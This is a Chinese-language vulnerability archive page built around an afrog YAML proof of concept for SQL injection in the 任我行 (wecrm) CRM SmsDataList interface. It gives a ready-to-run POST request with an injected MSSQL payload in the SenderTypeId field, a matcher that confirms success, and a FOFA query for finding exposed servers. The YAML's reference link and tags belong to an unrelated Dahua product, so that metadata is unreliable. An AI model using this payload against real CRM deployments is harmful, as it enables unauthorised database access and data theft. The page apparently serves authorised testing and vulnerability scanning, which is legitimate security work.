---
title: 'wecrm-smsdatalist-sqli: 任我行 CRM SmsDataList SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wecrm CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wecrm-smsdatalist-sqli.yaml
biupoc_url: https://poc.biu.life/ti/-6vx5ZPyBCqM2ICenSSxNQxqr84p-Am_pAMWc68NYfZC7YeMdbBv1IVzirhlWktSYTHfcPOMFyGcRTNnBy8y1gJ5Ctx6NUUXPzjWf0Ac-LN5h-DDh8V1kUU
references:
- https://github.com/AboSteam/POPC/blob/main/%E4%BB%BB%E6%88%91%E8%A1%8C%20CRM%20SmsDataList%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E4%BB%BB%E6%88%91%E8%A1%8C/%E4%BB%BB%E6%88%91%E8%A1%8C%20CRM%20SmsDataList%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.mhtsec.com/323/
- https://gitee.com/hxyue/POC1/blob/main/%E4%BB%BB%E6%88%91%E8%A1%8C%20CRM%20SmsDataList%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4919.html
- https://cn-sec.com/archives/2357829.html
- https://cn-sec.com/archives/2369145.html
- https://cn-sec.com/archives/2018336.html
- https://blog.csdn.net/weixin_44895005/article/details/134107671
- https://cn-sec.com/archives/2441397.html
---

# wecrm-smsdatalist-sqli: 任我行 CRM SmsDataList SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-6vx5ZPyBCqM2ICenSSxNQxqr84p-Am_pAMWc68NYfZC7YeMdbBv1IVzirhlWktSYTHfcPOMFyGcRTNnBy8y1gJ5Ctx6NUUXPzjWf0Ac-LN5h-DDh8V1kUU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wecrm CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

任我行 CRM SmsDataList 接口存在SQL注入漏洞，攻击者通过漏洞可以执行任意数据库语句，获取敏感信息FOFA: "欢迎使用任我行CRM"

## PoC

```yaml
id: wecrm-smsdatalist-sqli

info:
  name: 任我行 CRM SmsDataList SQL注入漏洞
  author: peiqi
  severity: high
  verified: true
  description: |
    任我行 CRM SmsDataList 接口存在SQL注入漏洞，攻击者通过漏洞可以执行任意数据库语句，获取敏感信息
    FOFA: "欢迎使用任我行CRM"
  reference:
    - https://peiqi.wgpsec.org/wiki/iot/大华/大华%20智慧园区综合管理平台%20getFaceCapture%20SQL注入漏洞.html
  tags: dahua,sqli
  created: 2023/08/13

rules:
  r0:
    request:
      method: POST
      path: /SMS/SmsDataList/?pageIndex=1&pageSize=30
      body: /Keywords=&StartSendDate=2020-06-17&EndSendDate=2020-09-17&SenderTypeId=0000000000'%20and%201=convert(int,(sys.fn_sqlvarbasetostr(HASHBYTES('MD5','123123'))))%20AND%20'CvNI'='CvNI
    expression: response.status == 200 && response.body.bcontains(b'"message":') && response.body.bcontains(b'4297f44b13955235245b2497399d7a93')
expression: r0()
```

独立文件：[`pocs/2025/2025_wecrm-smsdatalist-sqli-任我行-crm-smsdatalist-sql注入漏洞.yaml`](../../pocs/2025/2025_wecrm-smsdatalist-sqli-任我行-crm-smsdatalist-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/wecrm-smsdatalist-sqli.yaml
- https://github.com/AboSteam/POPC/blob/main/%E4%BB%BB%E6%88%91%E8%A1%8C%20CRM%20SmsDataList%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E4%BB%BB%E6%88%91%E8%A1%8C/%E4%BB%BB%E6%88%91%E8%A1%8C%20CRM%20SmsDataList%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://www.mhtsec.com/323/
- https://gitee.com/hxyue/POC1/blob/main/%E4%BB%BB%E6%88%91%E8%A1%8C%20CRM%20SmsDataList%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2023-4919.html
- https://cn-sec.com/archives/2357829.html
- https://cn-sec.com/archives/2369145.html
- https://cn-sec.com/archives/2018336.html
- https://blog.csdn.net/weixin_44895005/article/details/134107671
- https://cn-sec.com/archives/2441397.html
